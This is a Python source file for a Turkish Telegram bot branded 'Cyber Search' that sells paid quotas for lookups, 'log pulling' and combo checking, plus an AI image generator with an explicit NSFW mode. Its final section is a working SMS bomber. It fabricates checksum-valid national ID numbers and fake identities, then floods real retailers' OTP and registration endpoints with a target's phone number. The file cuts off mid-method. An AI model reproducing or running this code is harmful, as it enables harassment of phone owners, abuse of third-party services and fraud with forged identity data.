    mk.add(_btn(f"{TGID_PACKAGE_25} Sorgu — {TGID_PRICE_25}", "tgid_buy_25", "primary", icon="search"))
    mk.add(_btn(f"{TGID_PACKAGE_50} Sorgu — {TGID_PRICE_50}", "tgid_buy_50", "success", icon="search"))
    mk.add(_btn(f"{TGID_PACKAGE_100} Sorgu — {TGID_PRICE_100}", "tgid_buy_100", "danger", icon="search"))
    mk.add(_btn("Geri", "tool_tgid", "danger", icon="back"))
    return mk

def aiimg_kb(user_id):
    mk = InlineKeyboardMarkup(row_width=1)
    free_used = aiimg_get_free_used(user_id)
    try:
        free_left = max(0, AIIMG_FREE_LIMIT - free_used)
    except Exception:
        free_left = max(0, 1 - free_used)
    balance = aiimg_get_balance(user_id)
    if user_id == ADMIN_ID:
        durum = "Admin — Sınırsız"
    else:
        durum = f"Free: {free_left}  |  Bakiye: {balance}"
    mk.add(_btn(f"{durum}", "noop", icon="search"))
    mk.add(_btn("Normal Generate", "aiimg_normal", "primary", icon="image"))
    mk.add(_btn("+18 NSFW Generate", "aiimg_nsfw", "danger", icon="nsfw"))
    mk.add(_btn("Hak Satın Al", "aiimg_packages", "success", icon="premium"))
    mk.add(_btn("Geri", "goto_tools", "danger", icon="back"))
    return mk

def aiimg_packages_kb():
    mk = InlineKeyboardMarkup(row_width=1)
    mk.add(_btn(f"10 Hak — {AIIMG_PRICE_10}", "aiimg_buy_10", "success", icon="star"))
    mk.add(_btn(f"20 Hak — {AIIMG_PRICE_20}", "aiimg_buy_20", "success", icon="star"))
    mk.add(_btn(f"30 Hak — {AIIMG_PRICE_30}", "aiimg_buy_30", "primary", icon="star"))
    mk.add(_btn(f"50 Hak — {AIIMG_PRICE_50}", "aiimg_buy_50", "primary", icon="star"))
    mk.add(_btn(f"100 Hak — {AIIMG_PRICE_100}", "aiimg_buy_100", "danger", icon="star"))
    mk.add(_btn("Geri", "tool_aiimg", "danger", icon="back"))
    return mk

def _aiimg_miaitool(prompt):
    """Arkadaş API — normal VPS'te çalışır, Railway'de genelde 405 verir."""
    payload = {
        "prompt": prompt,
        "size": AIIMG_SIZE,
        "function": "ai-image-generator-text2image",
        "source_url": AIIMG_SOURCE_URL,
    }
    response = requests.post(AIIMG_API_URL, data=payload, timeout=25)
    print("[AIIMG] miaitool submit:", response.status_code, (response.text or "")[:200])

    if response.status_code == 405 or not response.text or not response.text.strip():
        return None  # fallback'e düş
    raw = response.text.strip()
    if raw.startswith("<") or "Not Allowed" in raw:
        return None

    try:
        data = response.json()
    except Exception:
        return None

    task_id = data.get("task_id")
    if not task_id:
        return None

    print(f"[AIIMG] miaitool task_id: {task_id}")
    status_payload = {"task_id": task_id, "source_url": "https://google.com"}

    for i in range(40):
        time.sleep(2.5)
        try:
            status_res = requests.post(AIIMG_API_URL, data=status_payload, timeout=20)
            if not status_res.text or not status_res.text.strip():
                continue
            result = status_res.json()
        except Exception:
            continue

        task_status = result.get("task_status") or result.get("status")
        print(f"[AIIMG] miaitool [{i+1}] {task_status}")

        if task_status == "SUCCEEDED":
            url = result.get("url")
            return url if url else None
        if task_status == "FAILED":
            return None
    return None


def _aiimg_pollinations(prompt):
    """Railway / cloud uyumlu fallback — her yerden çalışır."""
    from urllib.parse import quote
    encoded = quote(prompt)
    image_url = (
        f"{AIIMG_FALLBACK_URL}{encoded}"
        f"?width={AIIMG_WIDTH}&height={AIIMG_HEIGHT}"
        f"&nologo=true&enhance=true&seed={randint(1, 999999)}"
    )
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Accept": "image/*,*/*",
    }
    r = requests.get(image_url, headers=headers, timeout=90)
    print("[AIIMG] pollinations:", r.status_code, r.headers.get("content-type"), len(r.content))
    if r.status_code != 200 or len(r.content) < 2000:
        return None

    # Dosyaya kaydet, Telegram'a dosya olarak gidecek
    os.makedirs("aiimg_tmp", exist_ok=True)
    fname = f"aiimg_tmp/{uuid.uuid4().hex}.jpg"
    with open(fname, "wb") as f:
        f.write(r.content)
    return fname


def aiimg_generate(prompt, is_nsfw=False):
    """
    1) Önce arkadaş API (miaitool) dener
    2) 405 / hata olursa Pollinations fallback (Railway için)
    Dönüş: (True, url_veya_dosya_yolu) veya (False, hata_mesajı)
    """
    try:
        final_prompt = prompt.strip()
        if is_nsfw:
            final_prompt = f"NSFW, explicit, adult content, {final_prompt}"

        # 1) Miaitool dene
        try:
            result = _aiimg_miaitool(final_prompt)
            if result:
                print("[AIIMG] ✅ miaitool başarılı")
                return True, result
        except Exception as e:
            print(f"[AIIMG] miaitool hata: {e}")

        # 2) Fallback: Pollinations (Railway'de çalışır)
        print("[AIIMG] → Pollinations fallback...")
        result = _aiimg_pollinations(final_prompt)
        if result:
            print("[AIIMG] ✅ pollinations başarılı")
            return True, result

        return False, "❌ Resim üretilemedi. Her iki API de cevap vermedi. Tekrar dene."
    except requests.exceptions.Timeout:
        return False, "⏰ Zaman aşımı. Tekrar dene."
    except requests.exceptions.ConnectionError:
        return False, "🌐 Bağlantı hatası."
    except Exception as e:
        return False, f"❌ Hata: <code>{e}</code>"

def aiimg_process(msg, bot_instance, is_nsfw=False):
    uid = msg.from_user.id
    username = msg.from_user.username or ""
    prompt = (msg.text or "").strip()
    if not prompt or len(prompt) < 3:
        bot_instance.reply_to(msg, "❌ Prompt en az 3 karakter olmalı!\nÖrnek: <code>beautiful woman in red dress, cinematic lighting</code>", parse_mode="HTML")
        return
    allowed, source = aiimg_can_gen(uid)
    if not allowed:
        free_left = max(0, AIIMG_FREE_LIMIT - aiimg_get_free_used(uid))
        bot_instance.reply_to(msg,
            f"❌ <b>Hakkınız kalmadı!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━\n"
            f"🆓 Free kalan: <b>{free_left}</b>/{AIIMG_FREE_LIMIT}\n"
            f"💰 Bakiye: <b>{aiimg_get_balance(uid)}</b>\n\n"
            f"💎 <b>Hak satın almak için butona bas:</b>",
            reply_markup=aiimg_packages_kb(), parse_mode="HTML")
        return
    wait = bot_instance.reply_to(msg, f"🎨 <b>Resim üretiliyor...</b>\n📝 Prompt: <code>{prompt[:80]}</code>\n⏳ 30-90 saniye sürebilir...", parse_mode="HTML")
    success, result = aiimg_generate(prompt, is_nsfw=is_nsfw)
    if not success:
        try:
            bot_instance.edit_message_text(result, msg.chat.id, wait.message_id, parse_mode="HTML")
        except:
            bot_instance.send_message(msg.chat.id, result, parse_mode="HTML")
        aiimg_log(uid, username, prompt, is_nsfw, "FAIL", str(result)[:100])
        return
    aiimg_use_credit(uid)
    free_left = max(0, AIIMG_FREE_LIMIT - aiimg_get_free_used(uid))
    balance = aiimg_get_balance(uid)
    mode = "🔥 +18 NSFW" if is_nsfw else "🎨 Normal"
    caption = (
        f"✅ <b>AI Image Hazır!</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"📝 <b>Prompt:</b> <code>{prompt[:120]}</code>\n"
        f"🎯 Mod: {mode}\n"
        f"📊 Kalan → Free: {free_left}/{AIIMG_FREE_LIMIT} | Bakiye: {balance}\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"🤖 🕵🏻 Cyber Search | @dijitaliz"
    )
    try:
        # result = yerel dosya yolu VEYA http URL
        if isinstance(result, str) and result.startswith("http"):
            bot_instance.send_photo(msg.chat.id, result, caption=caption, parse_mode="HTML")
        elif isinstance(result, str) and os.path.exists(result):
            with open(result, "rb") as photo:
                bot_instance.send_photo(msg.chat.id, photo, caption=caption, parse_mode="HTML")
        else:
            bot_instance.send_photo(msg.chat.id, result, caption=caption, parse_mode="HTML")
        try:
            bot_instance.delete_message(msg.chat.id, wait.message_id)
        except:
            pass
    except Exception as e:
        bot_instance.send_message(
            msg.chat.id,
            f"⚠️ Fotoğraf gönderilemedi: <code>{e}</code>\n\n{caption}",
            parse_mode="HTML"
        )
    finally:
        # Geçici dosyayı sil
        if isinstance(result, str) and result.startswith("aiimg_tmp") and os.path.exists(result):
            try:
                os.remove(result)
            except:
                pass
    aiimg_log(uid, username, prompt, is_nsfw, "OK", str(result)[:150])

# ══════════════════════════════════════════════════════════════
#  MULTI-BOT MANAGEMENT
# ══════════════════════════════════════════════════════════════
_CHILD_PROCS = {}
_PROC_LOCK = threading.Lock()

def _get_python_exe(): return sys.executable

# Kullanıcı adım durumları (next_step kaybolmasın diye)
USER_STATES = {}  # user_id -> {"action": "addbot"|"php2py", ...}

def clear_user_flow(bot_instance, user_id, chat_id=None):
    """Onceki next_step ve state temizle (spam / kilit onleme)."""
    try:
        USER_STATES.pop(user_id, None)
        _state_ts.pop(user_id, None)
    except Exception:
        pass
    for cid in (chat_id, user_id):
        if cid is None:
            continue
        try:
            bot_instance.clear_step_handler_by_chat_id(cid)
        except Exception:
            pass


# ══════════════════════════════════════════════════════════════
#  GUVENLIK MOTORU
# ══════════════════════════════════════════════════════════════
_rate_bucket = {}
_cooldown = {}
_flood_hits = {}
_temp_bans = {}
_state_ts = {}
_sec_lock = threading.Lock()


def _sec_prune(arr, window):
    now = time.time()
    return [x for x in arr if now - x < window]


def security_temp_banned(uid):
    if uid == ADMIN_ID:
        return False, 0
    until = _temp_bans.get(uid, 0)
    now = time.time()
    if until > now:
        return True, int(until - now)
    if until:
        _temp_bans.pop(uid, None)
    return False, 0


def security_set_temp_ban(uid, seconds=None, reason="flood"):
    if uid == ADMIN_ID:
        return
    seconds = FLOOD_TEMP_BAN_SEC if seconds is None else seconds
    _temp_bans[uid] = time.time() + seconds
    print(f"[SEC] temp ban uid={uid} {seconds}s ({reason})")


def security_rate(uid, kind="msg"):
    """kind: msg | cb | query -> (ok, wait_sec, reason)"""
    if uid == ADMIN_ID:
        return True, 0, ""
    banned, left = security_temp_banned(uid)
    if banned:
        return False, left, "temp_ban"
    limits = {
        "msg": (RATE_LIMIT_MESSAGES, 60),
        "cb": (RATE_LIMIT_CALLBACKS, 60),
        "query": (RATE_LIMIT_QUERIES, 60),
    }
    max_n, window = limits.get(kind, (RATE_LIMIT_MESSAGES, 60))
    key = (uid, kind)
    with _sec_lock:
        arr = _sec_prune(_rate_bucket.get(key, []), window)
        if len(arr) >= max_n:
            _rate_bucket[key] = arr
            wait = int(window - (time.time() - arr[0])) + 1
            return False, max(1, wait), "rate"
        arr.append(time.time())
        _rate_bucket[key] = arr
        hits = _sec_prune(_flood_hits.get(uid, []), FLOOD_WINDOW_SEC)
        hits.append(time.time())
        _flood_hits[uid] = hits
        if len(hits) >= FLOOD_STRIKE_LIMIT:
            security_set_temp_ban(uid, FLOOD_TEMP_BAN_SEC, "flood")
            return False, FLOOD_TEMP_BAN_SEC, "flood"
    return True, 0, ""


def security_cooldown(uid):
    if uid == ADMIN_ID:
        return True, 0
    last = _cooldown.get(uid, 0)
    wait = QUERY_COOLDOWN_SEC - (time.time() - last)
    if wait > 0:
        return False, wait
    return True, 0


def security_mark_query(uid):
    _cooldown[uid] = time.time()


def security_touch_state(uid):
    _state_ts[uid] = time.time()


def security_get_state(uid):
    st = USER_STATES.get(uid)
    if not st:
        return None
    ts = 0
    if isinstance(st, dict):
        ts = st.get("_ts") or 0
    ts = ts or _state_ts.get(uid) or 0
    if not ts:
        ts = time.time()
        _state_ts[uid] = ts
        if isinstance(st, dict):
            st["_ts"] = ts
    if (time.time() - float(ts)) > MAX_STATE_AGE_SEC:
        USER_STATES.pop(uid, None)
        _state_ts.pop(uid, None)
        return None
    return st


def security_set_state(uid, **kwargs):
    kwargs["_ts"] = time.time()
    USER_STATES[uid] = kwargs
    _state_ts[uid] = kwargs["_ts"]


def security_sanitize_text(text, max_len=None):
    max_len = MAX_TEXT_LEN if max_len is None else max_len
    if text is None:
        return ""
    text = str(text).replace("\x00", "").strip()
    if len(text) > max_len:
        text = text[:max_len]
    return "".join(ch for ch in text if ch in "\n\t" or ord(ch) >= 32)


def security_safe_callback(data):
    data = (data or "").strip()[:120]
    if not data:
        return None
    # sms callback icinde mail/telefon olabilir
    if not re.match(r"^[a-zA-Z0-9_\-\.@+]+$", data):
        return None
    return data


def security_chat_ok(obj):
    if not PRIVATE_ONLY:
        return True
    try:
        chat = obj.chat if hasattr(obj, "chat") else obj.message.chat
        return chat.type == "private"
    except Exception:
        return True


def security_block_msg(reason, wait=0):
    if reason == "private":
        return "🛡️ Bu bot yalnızca özel sohbette çalışır."
    if reason == "temp_ban":
        return f"🛡️ Çok fazla istek. {int(wait)} sn sonra tekrar dene."
    if reason == "rate":
        return f"🛡️ Yavaşla. {int(wait)} sn bekle."
    if reason == "flood":
        return f"🛡️ Flood koruması: {int(wait)} sn geçici engel."
    if reason == "cooldown":
        return f"🛡️ Sorgular arası {float(wait):.1f} sn bekle."
    if reason == "ban":
        return "🚫 Hesabın yasaklı."
    return "🛡️ İşlem engellendi."


# ══════════════════════════════════════════════════════════════
#  BAKIM MODU + HATA OZETI + ORTAK PAKET
# ══════════════════════════════════════════════════════════════
_ERROR_LOG = []  # {ts, where, msg}
_ERROR_LOCK = threading.Lock()
BOT_STARTED_AT = time.time()


def is_maintenance():
    try:
        return Path(MAINTENANCE_FILE).exists()
    except Exception:
        return False


def set_maintenance(on: bool):
    try:
        pth = Path(MAINTENANCE_FILE)
        if on:
            pth.write_text(datetime.now().strftime("%Y-%m-%d %H:%M:%S"), encoding="utf-8")
        else:
            if pth.exists():
                pth.unlink()
        return True
    except Exception as e:
        print(f"[MAINT] {e}")
        return False


def maintenance_message():
    return (
        "🛠️ <b>Bakım modu</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "Bot şu an bakımdadır.\n"
        "Lütfen daha sonra tekrar dene.\n\n"
        "👨‍💻 @dijitaliz"
    )


def enforce_maintenance(user_id):
    """True = engelle. Admin muaf."""
    if user_id == ADMIN_ID:
        return False
    return is_maintenance()


def log_bot_error(where, msg):
    try:
        with _ERROR_LOCK:
            _ERROR_LOG.append({
                "ts": time.time(),
                "where": str(where)[:80],
                "msg": str(msg)[:300],
            })
            if len(_ERROR_LOG) > 200:
                del _ERROR_LOG[:50]
    except Exception:
        pass


def error_summary_text(hours=1):
    cutoff = time.time() - hours * 3600
    with _ERROR_LOCK:
        recent = [e for e in _ERROR_LOG if e["ts"] >= cutoff]
        total = len(_ERROR_LOG)
    lines = [
        f"⚠️ <b>Hata özeti</b> (son {hours} saat)",
        f"Kritik/kayıtlı: <b>{len(recent)}</b>",
        f"Bellekte toplam: <b>{total}</b>",
        "━━━━━━━━━━━━━━━━━━━━━",
    ]
    if not recent:
        lines.append("Son saatte kayıtlı hata yok.")
    else:
        for e in recent[-15:]:
            tstr = datetime.fromtimestamp(e["ts"]).strftime("%H:%M:%S")
            lines.append(f"• <code>{tstr}</code> [{e['where']}] {e['msg'][:80]}")
    return "\n".join(lines)


def bot_status_text():
    up = int(time.time() - BOT_STARTED_AT)
    h, rem = divmod(up, 3600)
    m, s = divmod(rem, 60)
    maint = "🛠️ AÇIK" if is_maintenance() else "✅ Kapalı"
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("SELECT COUNT(*) FROM users")
        users = c.fetchone()[0]
        conn.close()
    except Exception:
        users = "?"
    with _ERROR_LOCK:
        err_1h = len([e for e in _ERROR_LOG if e["ts"] >= time.time() - 3600])
    return (
        "📡 <b>Bot durumu</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        f"🟢 Çalışıyor\n"
        f"⏱ Uptime: <b>{h}s {m}d {s}sn</b>\n"
        f"🛠️ Bakım: <b>{maint}</b>\n"
        f"👥 Kullanıcı (DB): <b>{users}</b>\n"
        f"⚠️ Hata (1s): <b>{err_1h}</b>\n"
        f"📅 {datetime.now().strftime('%d.%m.%Y %H:%M:%S')}"
    )


def packages_kb(service="sx"):
    """Hak bitince ortak satin al klavyesi."""
    mk = InlineKeyboardMarkup(row_width=1)
    service = (service or "sx").lower()
    if service in ("sx", "lmnx", "searchx"):
        mk.add(_btn(f"SearchX 1 Gün — {SEARCHX_PRICE_DAY}", "buy_sx_day", "primary", icon="search"))
        mk.add(_btn(f"SearchX 1 Hafta — {SEARCHX_PRICE_WEEK}", "buy_sx_week", "success", icon="search"))
        mk.add(_btn(f"SearchX 1 Ay — {SEARCHX_PRICE_MONTH}", "buy_sx_month", "primary", icon="search"))
        mk.add(_btn("Tüm paketler", "buy_lmnx", "success", icon="star"))
    elif service == "log":
        mk.add(_btn(f"LOG Premium — {LOG_PRICE}", "buy_log", "danger", icon="premium"))
        mk.add(_btn("Davet et — Kazan", "ref_panel_log", "success", icon="gift"))
    elif service == "tgid":
        mk.add(_btn("TG-ID Paketler", "tgid_packages", "primary", icon="star"))
    elif service == "accid":
        mk.add(_btn("Account ID Paketler", "accid_packages", "primary", icon="star"))
    elif service == "aiimg":
        mk.add(_btn("AI Image Hak Al", "aiimg_packages", "success", icon="search"))
    else:
        mk.add(_btn(f"SearchX 1 Gün — {SEARCHX_PRICE_DAY}", "buy_sx_day", "primary", icon="search"))
    mk.add(_btn("Ana Menu", "goto_home", "success", icon="home"))
    return mk

def quota_denied_text(service="sx", extra=""):
    names = {
        "sx": "SearchX 😈",
        "log": "Log Çekme",
        "tgid": "Telegram ID",
        "aiimg": "AI Image",
        "accid": "Account ID",
        "hotmail": "Hotmail",
    }
    title = names.get(service, "Servis")
    txt = (
        f"❌ <b>Hak/paket gerekli</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"🔒 {title} için hakkın yok veya bitti.\n"
    )
    if extra:
        txt += f"{extra}\n"
    txt += "\n💎 Aşağıdan paket seç:"
    return txt


def send_quota_denied(bot_instance, chat_id, service="sx", extra=""):
    try:
        bot_instance.send_message(
            chat_id,
            quota_denied_text(service, extra),
            reply_markup=packages_kb(service),
            parse_mode="HTML",
        )
    except Exception as e:
        log_bot_error("send_quota_denied", e)




def is_main_menu_text(text):
    t = (text or "").strip()
    if not t:
        return False
    low = t.lower()
    keys = (
        "araçlar", "araclar", "tools", "الأدوات",
        "ana menü", "ana menu", "home",
        "combo çek", "combo check", "combo",
        "istatistik", "statistics",
        "profil", "profile",
        "lider", "leaderboard",
        "api değiştir", "api",
        "yardım", "yardim", "help",
    )
    return any(k in low for k in keys)


def open_tools_menu(bot_instance, chat_id, user_id):
    """Araçlar menusunu guvenli ac."""
    clear_user_flow(bot_instance, user_id, chat_id)
    kb = None
    try:
        kb = tools_kb(user_id)
    except Exception as e:
        print(f"[open_tools] tools_kb: {e}")
    txt = "🛠 Kullanmak istediğin aracı seç:"
    try:
        txt = s(user_id, "select_op")
    except Exception:
        pass
    try:
        bot_instance.send_message(chat_id, txt, reply_markup=kb)
    except Exception as e:
        print(f"[open_tools] send: {e}")
        try:
            bot_instance.send_message(chat_id, "🛠 Araçlar", reply_markup=kb)
        except Exception as e2:
            print(f"[open_tools] fatal: {e2}")


def register_step(bot_instance, msg, handler):
    """next_step: ana menu tusunda iptal + menu ac."""
    def _wrap(m):
        try:
            uid = m.from_user.id
            text = (m.text or "").strip()
            if is_main_menu_text(text):
                clear_user_flow(bot_instance, uid, m.chat.id)
                if any(x in text for x in ("Araçlar", "Araclar", "Tools", "الأدوات")) or "araç" in text.lower() or "arac" in text.lower():
                    open_tools_menu(bot_instance, m.chat.id, uid)
                return
            handler(m)
        except Exception as e:
            print(f"[register_step] {e}")
            try:
                bot_instance.reply_to(m, f"⚠️ İşlem hatası: {e}")
            except Exception:
                pass
    try:
        bot_instance.register_next_step_handler(msg, _wrap)
    except Exception as e:
        print(f"[register_step] fail: {e}")


def _load_registry():
    if not os.path.exists(BOT_REGISTRY_FILE): return {}
    try:
        with open(BOT_REGISTRY_FILE, "r", encoding="utf-8") as f: return json.load(f)
    except: return {}

def _save_registry(registry):
    with open(BOT_REGISTRY_FILE, "w", encoding="utf-8") as f:
        json.dump(registry, f, indent=2)

def _validate_bot_token(token):
    """Telegram getMe ile token doğrula. (ok, info_or_error)"""
    try:
        r = requests.get(f"https://api.telegram.org/bot{token}/getMe", timeout=15)
        data = r.json()
        if data.get("ok") and data.get("result"):
            return True, data["result"]
        return False, data.get("description") or "Geçersiz token"
    except Exception as e:
        return False, str(e)

def _spawn_bot(token, owner_id=None):
    if token == BOT_TOKEN:
        print(f"[SPAWN] ⚠️ Ana bot token'ı spawn edilemez!")
        return False, "Ana bot token'ı eklenemez"
    ok, info = _validate_bot_token(token)
    if not ok:
        return False, f"Token geçersiz: {info}"
    with _PROC_LOCK:
        if token in _CHILD_PROCS:
            if _CHILD_PROCS[token].poll() is None:
                return False, "Bu token zaten çalışıyor"
        script_path = os.path.abspath(__file__)
        python_exe = _get_python_exe()
        args = [python_exe, script_path, "--bot", token, "--owner", str(owner_id)]
        try:
            proc = subprocess.Popen(
                args,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                stdin=subprocess.DEVNULL,
                creationflags=subprocess.CREATE_NO_WINDOW if sys.platform == "win32" else 0,
                start_new_session=True,
            )
            time.sleep(1.5)
            if proc.poll() is not None:
                # Process hemen çıktı — yine de registry'ye kaydet
                print(f"[SPAWN] Process exited early code={proc.poll()}")
            _CHILD_PROCS[token] = proc
            registry = _load_registry()
            registry[token] = {
                "owner_id": owner_id,
                "pid": proc.pid,
                "username": info.get("username", ""),
                "first_name": info.get("first_name", ""),
                "added": datetime.now().isoformat(),
            }
            _save_registry(registry)
            uname = info.get("username") or info.get("first_name") or "bot"
            return True, uname
        except Exception as e:
            print(f"[ERROR] Failed to spawn bot: {e}")
            return False, str(e)

def _php_to_python(php_code):
    """Temel PHP → Python çevirisi (yaygın yapılar)."""
    code = php_code
    # Tag temizle
    code = re.sub(r"<\?php\s*", "", code, flags=re.I)
    code = re.sub(r"<\?\s*", "", code)
    code = re.sub(r"\?>", "", code)
    # Yorumlar
    code = re.sub(r"//(.*?)$", r"#\1", code, flags=re.M)
    code = re.sub(r"/\*(.*?)\*/", lambda m: "\n".join("# " + ln for ln in m.group(1).splitlines()), code, flags=re.S)
    # echo / print
    code = re.sub(r"\becho\s+", "print(", code)
    code = re.sub(r"\bprint\s+", "print(", code)
    # Satır sonu ; sonrası print kapanışı kabaca
    lines = []
    for line in code.splitlines():
        stripped = line.rstrip()
        if "print(" in stripped and stripped.endswith(";"):
            # print(xxx;  → print(xxx)
            stripped = stripped[:-1]
            if stripped.count("(") > stripped.count(")"):
                stripped += ")"
            line = stripped
        elif stripped.endswith(";"):
            line = stripped[:-1]
        lines.append(line)
    code = "\n".join(lines)
    # $degisken → degisken
    code = re.sub(r"\$([a-zA-Z_][a-zA-Z0-9_]*)", r"\1", code)
    # -> → .
    code = code.replace("->", ".")
    # . birleştirme (basit string)
    code = re.sub(r'"\s*\.\s*"', "", code)
    code = re.sub(r"'\s*\.\s*'", "", code)
    code = re.sub(r'(\w+)\s*\.\s*"', r'\1 + "', code)
    code = re.sub(r'"\s*\.\s*(\w+)', r'" + \1', code)
    # array(...) → [...]
    code = re.sub(r"\barray\s*\(([^)]*)\)", r"[\1]", code)
    # true/false/null
    code = re.sub(r"\btrue\b", "True", code, flags=re.I)
    code = re.sub(r"\bfalse\b", "False", code, flags=re.I)
    code = re.sub(r"\bnull\b", "None", code, flags=re.I)
    # function name($a) { → def name(a):
    code = re.sub(
        r"\bfunction\s+([a-zA-Z_][a-zA-Z0-9_]*)\s*\(([^)]*)\)\s*\{",
        lambda m: f"def {m.group(1)}({m.group(2)}):",
        code,
    )
    # if (x) { → if x:
    code = re.sub(r"\bif\s*\(([^)]+)\)\s*\{", r"if \1:", code)
    code = re.sub(r"\belseif\s*\(([^)]+)\)\s*\{", r"elif \1:", code)
    code = re.sub(r"\belse\s*\{", "else:", code)
    code = re.sub(r"\bwhile\s*\(([^)]+)\)\s*\{", r"while \1:", code)
    code = re.sub(r"\bforeach\s*\(\s*(\w+)\s+as\s+(\w+)\s*\)\s*\{", r"for \2 in \1:", code)
    code = re.sub(r"\bfor\s*\(([^)]+)\)\s*\{", r"for \1:  # TODO: PHP for", code)
    # === → ==, !== → !=
    code = code.replace("===", "==").replace("!==", "!=")
    # Süslü parantezleri kaldır (basit)
    code = code.replace("{", "").replace("}", "")
    # return
    code = re.sub(r"\breturn\b", "return", code)
    header = (
        "# -*- coding: utf-8 -*-\n"
        "# Converted from PHP by 🕵🏻 Cyber Search\n"
        "# Not: Otomatik çeviri — elle kontrol et!\n\n"
    )
    return header + code.strip() + "\n"

def start_saved_bots():
    registry = _load_registry()
    if not registry: return
    if BOT_TOKEN in registry:
        print(f"[MAIN] ⚠️ Ana bot token'ı registry'de, atlanıyor...")
        del registry[BOT_TOKEN]; _save_registry(registry)
    if not registry:
        print("[MAIN] Başlatılacak kayıtlı bot yok."); return
    print(f"[MAIN] Starting {len(registry)} saved bots...")
    for token, info in registry.items():
        _spawn_bot(token, info.get("owner_id"))

# ══════════════════════════════════════════════════════════════
#  SMS BOMBER
# ══════════════════════════════════════════════════════════════
_SMS_SESSIONS = {}
_SMS_LOCK = threading.Lock()

class SendSms:
    """SMS OTP servisleri — başarı/başarısız sayaçlı."""
    def __init__(self, phone, mail):
        rakam = []
        tcNo = ""
        rakam.append(randint(1, 9))
        for i in range(1, 9):
            rakam.append(randint(0, 9))
        rakam.append(((rakam[0] + rakam[2] + rakam[4] + rakam[6] + rakam[8]) * 7 - (rakam[1] + rakam[3] + rakam[5] + rakam[7])) % 10)
        rakam.append((sum(rakam[:10])) % 10)
        for r in rakam:
            tcNo += str(r)
        self.tc = tcNo
        self.phone = str(phone)
        self.mail = mail if mail else "".join(choice(ascii_lowercase) for _ in range(22)) + "@gmail.com"
        self.adet = 0      # başarılı
        self.fail = 0      # başarısız
        self.last_ok = ""  # son başarılı servis
        self.last_fail = ""  # son başarısız servis
        self._lock = threading.Lock()
        # keep-alive session — her istekte yeni TCP acilmasin
        self.session = requests.Session()
        self.session.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
            "Connection": "keep-alive",
            "Accept": "*/*",
        })
        adapter = requests.adapters.HTTPAdapter(pool_connections=50, pool_maxsize=50, max_retries=0)
        self.session.mount("https://", adapter)
        self.session.mount("http://", adapter)
        self.req_timeout = 10

    def _ok(self, name):
        with self._lock:
            self.adet += 1
            self.last_ok = name
        return True

    def _fail(self, name):
        with self._lock:
            self.fail += 1
            self.last_fail = name
        return False

    def KahveDunyasi(self):
        try:
            url = "https://api.kahvedunyasi.com:443/api/v1/auth/account/register/phone-number"
            headers = {"User-Agent":"Mozilla/5.0 (X11; Linux x86_64; rv:135.0) Gecko/20100101 Firefox/135.0","Accept":"application/json, text/plain, */*","Content-Type":"application/json","X-Language-Id":"tr-TR","X-Client-Platform":"web","Origin":"https://www.kahvedunyasi.com","Referer":"https://www.kahvedunyasi.com/"}
            r = self.session.post(url, headers=headers, json={"countryCode":"90","phoneNumber":self.phone}, timeout=self.req_timeout)
            if r.json().get("processStatus") == "Success":
                self._ok("KahveDunyasi")
            else:
                self._fail("KahveDunyasi")
        except Exception:
            self._fail("KahveDunyasi")

    def Wmf(self):
        try:
            r = self.session.post("https://www.wmf.com.tr/users/register/",
                data={"confirm":"true","date_of_birth":"1956-03-01","email":self.mail,"email_allowed":"true","first_name":"Memati","gender":"male","last_name":"Bas","password":"31ABC..abc31","phone":f"0{self.phone}"}, timeout=self.req_timeout)
            if r.status_code == 202: self.adet += 1
        except: pass
    def Hepsiburada(self):
        try:
            url = "https://www.hepsiburada.com/api/Register/RegisterUser"
            r = self.session.post(url, json={"PhoneNumber":f"90{self.phone}","Email":self.mail,"Password":"Password123","FirstName":"Ahmet","LastName":"Yilmaz","Consent":True}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Trendyol(self):
        try:
            url = "https://www.trendyol.com/api/users/v1/register"
            r = self.session.post(url, json={"phoneNumber":f"90{self.phone}","email":self.mail,"password":"Password123","firstName":"Ali","lastName":"Demir","consent":True}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def N11(self):
        try:
            url = "https://www.n11.com/api/User/Register"
            r = self.session.post(url, json={"Phone":f"90{self.phone}","Email":self.mail,"Password":"Password123","Name":"Mehmet","Surname":"Kaya","Consent":True}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Sahibinden(self):
        try:
            url = "https://www.sahibinden.com/api/User/Register"
            r = self.session.post(url, json={"Phone":f"90{self.phone}","Email":self.mail,"Password":"Password123","FirstName":"Can","LastName":"Yilmaz","Consent":True}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Letgo(self):
        try:
            url = "https://api.letgo.com/api/v1/users"
            r = self.session.post(url, json={"phone":f"90{self.phone}","email":self.mail,"password":"Password123","name":"Ayse","surname":"Yilmaz"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Dolap(self):
        try:
            url = "https://www.dolap.com/api/v2/users"
            r = self.session.post(url, json={"phone":f"90{self.phone}","email":self.mail,"password":"Password123","username":f"user_{randint(1000,9999)}"}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
            if r.status_code in [200,201]: self.adet += 1
        except: pass
    def Gittigidiyor(self):
        try:
            url = "https://www.gittigidiyor.com/api/User/Register"
            r = self.session.post(url, json={"Phone":f"90{self.phone}","Email":self.mail,"Password":"Password123","Name":"Zeynep","Surname":"Demir","Consent":True}, headers={"User-Agent":"Mozilla/5.0"}, timeout=self.req_timeout)
